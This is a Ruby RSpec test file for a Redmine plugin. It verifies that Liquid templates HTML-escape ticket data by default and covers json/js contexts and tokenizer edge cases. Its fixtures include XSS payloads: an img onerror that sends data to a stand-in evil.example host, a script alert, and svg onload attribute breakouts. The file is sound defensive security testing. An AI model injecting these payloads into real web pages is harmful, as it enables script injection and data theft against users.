# frozen_string_literal: true

# ESCAPE BY DEFAULT (curator decision 2026-12-12): every `{{ }}` in a rendered document is
# HTML-escaped unless the value is marked safe. See `liquid/output_escaping.rb` for the seam
# and why it is not `Context#global_filter`.
#
# The real gem, its own invocation (spec_liquid/README.md), and in CI this file runs under
# Liquid 4.0.4 AND 5.x. Every example renders through `TemplateRenderer`, the single parse
# site every render path in the plugin reaches, with the drops a report really receives.
#
# RED ON a96e0a8. The hostile-field examples below were run against a96e0a8 before the fix:
# every one of them printed the payload verbatim (see docs/security-2026-12/escape-by-default/
# README.md for the counts). A test of the form "nothing executed" would have passed there too;
# these assert the BYTES, which is the only thing that discriminates.

require 'liquid'
require 'json'
require 'cgi'

require_relative 'support/drop_fakes'
require_relative '../lib/redmine_reporter_dashboards/liquid/drops'
require_relative '../lib/redmine_reporter_dashboards/liquid/template_renderer'

module RedmineReporterDashboards
  module Liquid
    RSpec.describe 'escape by default' do
      before do
        skip 'run with the real gem: rspec -r liquid spec_liquid' unless defined?(::Liquid::VERSION)
      end

      # The coordinator's measured payload, and the two classic shapes beside it: an element
      # with an event handler, a script element, and an attribute breakout.
      EXFIL  = %(<img src=x onerror="location='http://evil.example/?d='+1">)
      SCRIPT = '<script>alert(1)</script>'
      BREAK  = '"><svg onload=alert(1)>'
      PAYLOADS = { 'img onerror' => EXFIL, 'script' => SCRIPT, 'attribute breakout' => BREAK }.freeze

      let(:renderer) { TemplateRenderer.new(policy: ExecutionPolicy.report) }

      # `assigns` is positional and `context` is an option hash key rather than a keyword:
      # a String-keyed hash passed last would otherwise be read as keywords by Ruby 3.
      def render(source, assigns = {}, options = {})
        context = options.fetch(:context) { RenderContext.new(actor: Object.new) }
        result = renderer.render(source, render_context: context, assigns: assigns)
        raise "render failed: #{result.to_h}" if result.failure?

        result.body
      end

      def h(text)
        CGI.escapeHTML(text)
      end

      # ----------------------------------------------------------------
      # The six fields the brief names, through the real drops
      # ----------------------------------------------------------------

      PAYLOADS.each do |label, payload|
        describe "a #{label} payload in ticket data" do
          let(:actor) { DropFakes::User.new(id: 7, login: 'viewer', name: 'Viewer') }
          let(:author) { DropFakes::User.new(id: 1, login: 'author', name: payload) }
          let(:status) { DropFakes::NamedRecord.new(id: 5, name: 'Open', is_closed: false) }
          let(:project) do
            DropFakes::Record.new(id: 3, name: payload, identifier: 'survey', description: '', status: 1)
          end
          let(:note) do
            DropFakes::Record.new(id: 101, notes: payload, private_notes: false, user: author,
                                  journalized_id: 42,
                                  created_on: DropFakes::Time.new('2026-01-05T08:00:00Z'))
          end
          let(:record) do
            DropFakes::Record.new(
              { id: 42, subject: payload, description: payload, status: status, project: project,
                author: author, assigned_to: nil, parent: nil, status_id: 5, project_id: 3,
                author_id: 1, assigned_to_id: nil, tracker_id: 2,
                created_on: DropFakes::Time.new('2026-01-02T03:04:05Z') },
              loaded_associations: %i[status project author assigned_to]
            )
          end
          let(:batch) do
            DropFakes::Batch.new(
              custom_fields: { 20 => DropFakes::NamedRecord.new(id: 20, name: 'Department') },
              custom_field_values: { 42 => { 20 => payload } },
              related: { journals: { 42 => [note] } }
            )
          end
          let(:context) { RenderContext.new(actor: actor, batch: batch) }
          let(:assigns) do
            { 'issue' => Drops::IssueDrop.new(record, context: context),
              'project' => Drops::ProjectDrop.new(project, context: context) }
          end

          {
            'subject' => '{{ issue.subject }}',
            'description' => '{{ issue.description }}',
            'a journal note' => '{% for j in issue.journals.all %}{{ j.notes }}{% endfor %}',
            'a custom field value' => '{{ issue.custom_field_value["Department"] }}',
            'the project name' => '{{ project.name }}',
            'the issue project name' => '{{ issue.project.name }}',
            'a user name' => '{{ issue.author.name }}',
            'a user drop printed whole' => '{{ issue.author }}'
          }.each do |field, expression|
            it "prints #{field} as text" do
              body = render("<p>#{expression}</p>", assigns, { context: context })

              expect(body).to eq("<p>#{h(payload)}</p>")
              expect(body).not_to include('<img', '<script', '<svg')
            end
          end

          it 'escapes the subject inside a whole issue printed with to_s' do
            expect(render('{{ issue }}', assigns, { context: context })).to eq(h("#42 #{payload}"))
          end

          # `link` is the one html member: its markup survives, its parts stay escaped, once.
          it 'keeps issue.link as markup and its subject escaped exactly once' do
            body = render('{{ issue.link }}', assigns, { context: context })

            expect(body).to start_with('<a href="')
            expect(body).to include(">#42 #{h(payload)}</a>")
            expect(body).not_to include('&amp;lt;', '&amp;quot;')
          end
        end
      end

      # ----------------------------------------------------------------
      # E2: what counts as safe, and no double escaping
      # ----------------------------------------------------------------

      describe 'values already escaped by the template' do
        %w[escape h escape_once].each do |filter|
          it "`| #{filter}` renders exactly what it rendered before (no double escaping)" do
            expect(render("{{ x | #{filter} }}", 'x' => EXFIL)).to eq(h(EXFIL))
          end
        end

        it '`| escape_once` still leaves an existing entity alone' do
          expect(render('{{ x | escape_once }}', 'x' => 'a &amp; <b>')).to eq('a &amp; &lt;b&gt;')
        end

        # Independent review B1: a filter after `escape` used to make the value text again and
        # escape it twice. The whitespace, case and length filters now keep it safe.
        it 'keeps an escaped value escaped once through strip, case and truncate' do
          body = render('{{ x | escape | upcase }}|{{ x | escape | strip }}|' \
                        '{{ x | escape | truncate: 40 }}|{{ x | escape | truncate: 6 }}',
                        'x' => ' <b> & c ')

          expect(body).to eq(' &lt;B&gt; &amp; C |&lt;b&gt; &amp; c| &lt;b&gt; &amp; c |' \
                             ' &lt;b...')
        end

        # Second pass X2: a cut inside author markup let data become an attribute.
        it 'truncates a captured value as text, so a cut cannot leave author markup open' do
          body = render('{% capture c %}{{ s }} <a href="/x" class="k">go</a>{% endcapture %}' \
                        '{{ c | truncate: 39 }}<span title="{{ s }}">z</span>',
                        's' => 'onmouseover=alert(1) aaaaa')

          expect(body).not_to include('<a href')
          expect(body).to end_with('<span title="onmouseover=alert(1) aaaaa">z</span>')
        end

        it 'changes case on the text of markup, not on its tags and URLs' do
          body = render('{% capture c %}<a href="/issues/1">x</a>{% endcapture %}{{ c | upcase }}')

          expect(body).to eq('&lt;A HREF=&quot;/ISSUES/1&quot;&gt;X&lt;/A&gt;')
        end

        it 'escapes a data ellipsis given to truncate on a safe value' do
          expect(render('{{ x | escape | truncate: 3, e }}', 'x' => 'abcdef', 'e' => '<i>'))
            .to eq('&lt;i&gt;')
        end

        it 'does not keep safety through replace, which could turn entities back into markup' do
          expect(render('{{ x | escape | replace: "&lt;", "<" }}', 'x' => '<b>'))
            .to eq('&lt;b&amp;gt;')
        end

        # B2: escaping a captured (already safe) value does not escape it twice.
        it 'returns a safe value from escape and h unchanged' do
          body = render('{% capture c %}{{ n }}{% endcapture %}{{ c | escape }}|{{ c | h }}', 'n' => 'R&D "Ops"')

          expect(body).to eq('R&amp;D &quot;Ops&quot;|R&amp;D &quot;Ops&quot;')
        end
      end

      describe 'newline_to_br, append and prepend' do
        it 'newline_to_br escapes plain text first, so a description needs no raw' do
          expect(render('{{ d | newline_to_br }}', 'd' => "<b>\nx")).to eq("&lt;b&gt;<br />\nx")
        end

        it 'newline_to_br after escape gives the same bytes as before' do
          expect(render('{{ d | escape | newline_to_br }}', 'd' => "<b>\nx")).to eq("&lt;b&gt;<br />\nx")
        end

        it 'append to a safe value escapes the data side and stays markup' do
          body = render('{% capture o %}<b>{% endcapture %}{{ o | append: s | append: "</b>" }}', 's' => '<i>')

          expect(body).to eq('<b>&lt;i&gt;&lt;/b&gt;')
        end

        it 'append of two plain values is text' do
          expect(render('{{ "<b>" | append: s }}', 's' => '<i>')).to eq('&lt;b&gt;&lt;i&gt;')
        end

        it 'prepend mirrors append' do
          expect(render('{% capture o %}<hr>{% endcapture %}{{ s | prepend: o }}', 's' => '<i>'))
            .to eq('<hr>&lt;i&gt;')
        end
      end

      describe '`| json` and `| js` (ScriptSafe: raw in <script>/<style>, escaped elsewhere)' do
        let(:breakout) { %(" onmouseover=alert(1) x="' <b>&) }

        it '`| json` inside <script> is emitted as JSON and parses' do
          body = render('<script type="application/json">{{ x | json }}</script>',
                        'x' => [EXFIL, BREAK, "it's"])
          json = body[%r{<script type="application/json">(.*)</script>}m, 1]

          expect(JSON.parse(json)).to eq([EXFIL, BREAK, "it's"])
          expect(json).not_to include('&quot;', '&lt;', '&#39;')
        end

        it 'stays raw inside a tag body inside <script>, and inside <style>' do
          body = render('<script>{% for r in rows %}var a = {{ r | json }};{% endfor %}</script>' \
                        '<style>/* {{ c | json }} */</style>', 'rows' => ['x"y'], 'c' => 'q')

          expect(body).to eq('<script>var a = "x\\"y";</script><style>/* "q" */</style>')
        end

        # Independent review E1. Every spelling the review found printed an `onmouseover` on
        # both majors. The claim: the attribute value holds no quote, so nothing after it is
        # an attribute the data wrote. (An UNQUOTED attribute breaks on a space whatever the
        # escaping, as in every HTML templating language; that is a lint rule, `html.unquoted_attribute`.)
        {
          'direct' => '<div title="{{ v | json }}"></div>',
          'assigned' => '{% assign j = v | json %}<div title="{{ j }}"></div>',
          'captured' => '{% capture j %}{{ v | json }}{% endcapture %}<div title="{{ j }}"></div>',
          'through default' => '<div title="{{ v | json | default: 1 }}"></div>',
          'after a closed script' => '<script>1</script><div title="{{ v | json }}"></div>'
        }.each do |label, source|
          it "cannot leave an attribute: #{label}" do
            body = render(source, 'v' => breakout)

            expect(body).to match(%r{\A(?:<script>1</script>)?<div title="[^"<>]*"></div>\z}), body
          end
        end

        # Independent review, second pass, X1: a regexp found `<script>` in text that is not a
        # tag, and json then printed raw outside any script. Each of these must stay escaped.
        {
          'a comment' => '<!-- <script> -->',
          'an attribute value' => '<abbr title="<script> tag">x</abbr>',
          'a textarea' => '<textarea><script></textarea>',
          'a title' => '<title>about <style></title>',
          'an iframe srcdoc' => '<iframe srcdoc="<script>"></iframe>',
          'a capture never printed' => '{% capture open %}<script>{% endcapture %}',
          'an if branch not taken' => '{% if false %}<script>{% endif %}',
          'a raw tag' => '{% raw %}<script>{% endraw %}',
          'a closed script in a branch' => '<script>{% if true %}</script>{% endif %}'
        }.each do |label, prefix|
          it "is not fooled by <script> in #{label}" do
            body = render("#{prefix}<div title=\"{{ v | json }}\"></div><b title={{ v | js }}>",
                          'v' => breakout)
            tail = body[body.index('<div title=')..]

            # Since S3 an unquoted value cannot hold a space either: the whole `| js` output
            # stays one attribute value up to the tag's own `>`.
            expect(tail).to match(%r{\A<div title="[^"<>]*"></div><b title=[^\s"'<>`=]*>\z}), body
            expect(tail).not_to include(%(\\" onmouseover))
          end
        end

        # Third pass: what the tokenizer cannot model taints the rest of the document, and
        # markup it never read (a raw body, a safe value) is checked for being complete.
        {
          'an end tag with attributes' => '</p title="><script>">',
          'noscript' => '<noscript><script></noscript>',
          'xmp' => '<xmp><script></xmp>',
          'iframe content' => '<iframe><script></iframe>',
          'noembed' => '<noembed><script></noembed>',
          'noframes' => '<noframes><style></noframes>',
          'svg' => '<svg><script>',
          'a branch reset inside a comment' => '<!-- {% if f %}-->{% endif %} <script> -->',
          'a branch reset inside an attribute' => '<p title="{% if f %}"{% endif %} <script> ">',
          'a raw body opening a comment' => '{% raw %}<!--{% endraw %} <script> -->',
          'a safe value opening a comment' => '{{ "<!--" | raw }} <script> -->',
          'a printed capture opening xmp' => '{% capture o %}<xmp>{% endcapture %}{{ o }}<script></xmp>',
          'a tag name that only starts with script (dot)' => '<script.x>',
          'a tag name that only starts with script (underscore)' => '<script_x>',
          'a tag name with a vertical tab' => "<script\v>",
          'a tag name with a NUL' => "<script\0>"
        }.each do |label, prefix|
          it "is not fooled by #{label} (third pass)" do
            body = render("#{prefix}<div title=\"{{ v | json }}\"></div>", 'v' => breakout, 'f' => false)

            expect(body).not_to include(%(\\" onmouseover)), body
          end
        end

        it 'is not fooled by complete markup printed inside an attribute value' do
          source = '{% capture c %}<a href="/x">y</a>{% endcapture %}' \
                   '<p title="{{ c }} <script> "></p><div title="{{ v | json }}"></div>'

          # Read as the browser reads it (resolver, 2026-12-12): the capture's own quote ends
          # the title, its `<script>` then really opens a script, and everything after it is
          # script TEXT up to a `</script>` that never comes. No element, no handler.
          body = render(source, 'v' => breakout)
          script_at = body.index('<script>')
          expect(script_at).to be < body.index('onmouseover')
          expect(body[script_at..]).not_to include('</script')
        end

        {
          'after an empty comment' => '<!-->',
          'after a comment closed with --!>' => '<!-- x --!>',
          'after an ordinary comment' => '<!-- header -->',
          'after issue-style links and a capture' => '{% capture c %}<p>x</p>{% endcapture %}{{ c }}<a href="/i">i</a>'
        }.each do |label, prefix|
          it "still prints raw in a real data block #{label}" do
            body = render("#{prefix}<script>{{ rows | json }}</script>", 'rows' => ['a"b'])

            expect(body).to end_with('<script>["a\\"b"]</script>')
          end
        end

        it 'still prints raw inside a script whose opening tag carries Liquid' do
          body = render('<script type="application/json" id="d-{{ id }}">{{ rows | json }}</script>',
                        'id' => 7, 'rows' => [1, 'a"b'])

          expect(body).to eq('<script type="application/json" id="d-7">[1,"a\\"b"]</script>')
        end

        it 'escaped in an attribute, it decodes back to the JSON' do
          body = render('<div data-x="{{ v | json }}"></div>', 'v' => %(a"b))

          expect(JSON.parse(CGI.unescapeHTML(body[/data-x="([^"]*)"/, 1]))).to eq(%(a"b))
        end

        it '`| json` of a captured value carries its text, not entities (B3)' do
          body = render('{% capture c %}{{ n }}{% endcapture %}<script>{{ c | json }}</script>', 'n' => 'R&D')

          expect(body).to eq('<script>"R\\u0026D"</script>')
        end

        it '`| js` carries no quote, angle bracket or ampersand, so no attribute or tag ends early' do
          js = render('<script>{{ x | js }}</script>', 'x' => breakout)[%r{<script>(.*)</script>}, 1]

          expect(js).not_to match(/["'<>&]/)
        end

        it '`| json` carries no single quote, so a single-quoted attribute in a script string is safe' do
          json = render('<script>{{ x | json }}</script>', 'x' => "'")[%r{<script>(.*)</script>}, 1]

          expect(json).to eq('"\\u0027"')
        end
      end

      describe 'numbers, dates, booleans and nil' do
        it 'render as before' do
          body = render('{{ i }}|{{ f }}|{{ t }}|{{ n }}|{{ b }}',
                        'i' => 42, 'f' => 3.5, 't' => true, 'n' => nil, 'b' => false)

          expect(body).to eq('42|3.5|true||false')
        end

        it 'renders an array element by element, each escaped' do
          expect(render('{{ a }}', 'a' => ['<b>', 1, nil, '&'])).to eq('&lt;b&gt;1&amp;')
        end
      end

      # ----------------------------------------------------------------
      # Seam: output only, never assign
      # ----------------------------------------------------------------

      describe 'assign and comparisons see the real value' do
        it 'does not escape at assign time' do
          body = render('{% assign s = x %}{{ s | size }}|{% if s contains "<" %}yes{% endif %}|{{ s }}',
                        'x' => '<b>')

          expect(body).to eq('3|yes|&lt;b&gt;')
        end

        it 'escapes a literal string printed from a variable, because it is printed, not because it is a literal' do
          expect(render('{% assign b = "<b>x</b>" %}{{ b }}')).to eq('&lt;b&gt;x&lt;/b&gt;')
        end
      end

      describe '{% capture %}' do
        it 'is safe by construction: its literal markup stays, the data inside was escaped once' do
          body = render('{% capture row %}<td>{{ x }}</td>{% endcapture %}{{ row }}', 'x' => EXFIL)

          expect(body).to eq("<td>#{h(EXFIL)}</td>")
        end

        it 'nested captures do not escape twice' do
          body = render('{% capture a %}<i>{{ x }}</i>{% endcapture %}' \
                        '{% capture b %}<b>{{ a }}</b>{% endcapture %}{{ b }}', 'x' => '<')

          expect(body).to eq('<b><i>&lt;</i></b>')
        end

        it 'a whitespace filter keeps a captured value markup; replace makes it text, raw takes it back' do
          body = render('{% capture row %} <td>1</td> {% endcapture %}{{ row | strip }}|' \
                        '{{ row | replace: "1", "2" }}|{{ row | replace: "1", "2" | raw }}')

          expect(body).to eq('<td>1</td>| &lt;td&gt;2&lt;/td&gt; | <td>2</td> ')
        end
      end

      describe '`| raw`, the explicit way to print markup' do
        it 'prints author-written markup held in a variable' do
          expect(render('{% assign b = "<b>x</b>" %}{{ b | raw }}')).to eq('<b>x</b>')
        end

        it 'prints an array element by element, as Liquid does, not its inspect form (B5)' do
          expect(render('{% assign a = "<b>,<i>" | split: "," %}{{ a | raw }}')).to eq('<b><i>')
        end

        it 'prints nil as nothing' do
          expect(render('[{{ missing | raw }}]')).to eq('[]')
        end
      end

      describe 'tags that print a value' do
        it '{% cycle %} escapes data and keeps its literals' do
          body = render('{% for i in (1..2) %}{% cycle x, "<i>" %}{% endfor %}', 'x' => '<b>')

          expect(body).to eq('&lt;b&gt;<i>')
        end

        it '{% echo %} escapes, where Liquid has it' do
          skip "Liquid #{::Liquid::VERSION} has no echo tag" unless defined?(::Liquid::Echo)

          expect(render('{% echo x %}|{% liquid echo x %}', 'x' => '<b>')).to eq('&lt;b&gt;|&lt;b&gt;')
        end

        it 'escapes inside if, unless, case, for-else, tablerow and ifchanged bodies' do
          source = '{% if true %}{{ x }}{% endif %}{% unless false %}{{ x }}{% endunless %}' \
                   '{% case 1 %}{% when 1 %}{{ x }}{% endcase %}' \
                   '{% for y in empty_list %}{% else %}{{ x }}{% endfor %}' \
                   '{% tablerow y in one %}{{ x }}{% endtablerow %}' \
                   '{% ifchanged %}{{ x }}{% endifchanged %}'
          body = render(source, 'x' => '<b>', 'empty_list' => [], 'one' => [1])

          expect(body.scan('&lt;b&gt;').length).to eq(6)
          expect(body).not_to include('<b>')
        end
      end

      # The canary: if the marking ever stops applying (liquid-c, a future major), every render
      # fails instead of printing ticket markup.
      describe 'the once-per-process canary' do
        around do |example|
          TemplateRenderer.instance_variable_set(:@escaping_verified, nil)
          example.run
          TemplateRenderer.instance_variable_set(:@escaping_verified, nil)
        end

        it 'fails the render when output escaping is not in effect' do
          allow(OutputEscaping).to receive(:mark!) { |template| template }

          result = renderer.render('{{ x }}', render_context: RenderContext.new(actor: Object.new),
                                              assigns: { 'x' => '<b>' })

          expect(result).to be_failure
          expect(result.detail).to include('output escaping is not in effect')
        end

        it 'passes, and is remembered, when it is' do
          expect(render('{{ x }}', 'x' => '<')).to eq('&lt;')
          expect(TemplateRenderer.escaping_verified?).to be(true)
        end
      end

      describe 'partials' do
        it 'refuses {% include %} rather than rendering an unmarked template' do
          result = renderer.render("{% include 'x' %}", render_context: RenderContext.new(actor: Object.new))

          expect(result).to be_failure
        end
      end

      # ----------------------------------------------------------------
      # Golden: a template that already escapes renders byte-identical
      # ----------------------------------------------------------------

      describe 'a template that already escapes everything' do
        let(:fixtures) { File.expand_path('fixtures/escape_by_default', __dir__) }

        it 'renders byte-identical to its output on a96e0a8' do
          source   = File.read(File.join(fixtures, 'already_escaped.liquid'))
          expected = File.read(File.join(fixtures, 'already_escaped.html'))
          assigns  = { 'title' => 'Pumps & <valves>', 'rows' => [
            { 'subject' => EXFIL, 'status' => 'Open & "new"', 'notes' => 'a &amp; b <i>', 'hours' => 2.5 },
            { 'subject' => BREAK, 'status' => "it's", 'notes' => SCRIPT, 'hours' => 10 }
          ] }

          expect(render(source, assigns)).to eq(expected)
        end
      end
    end
  end
end
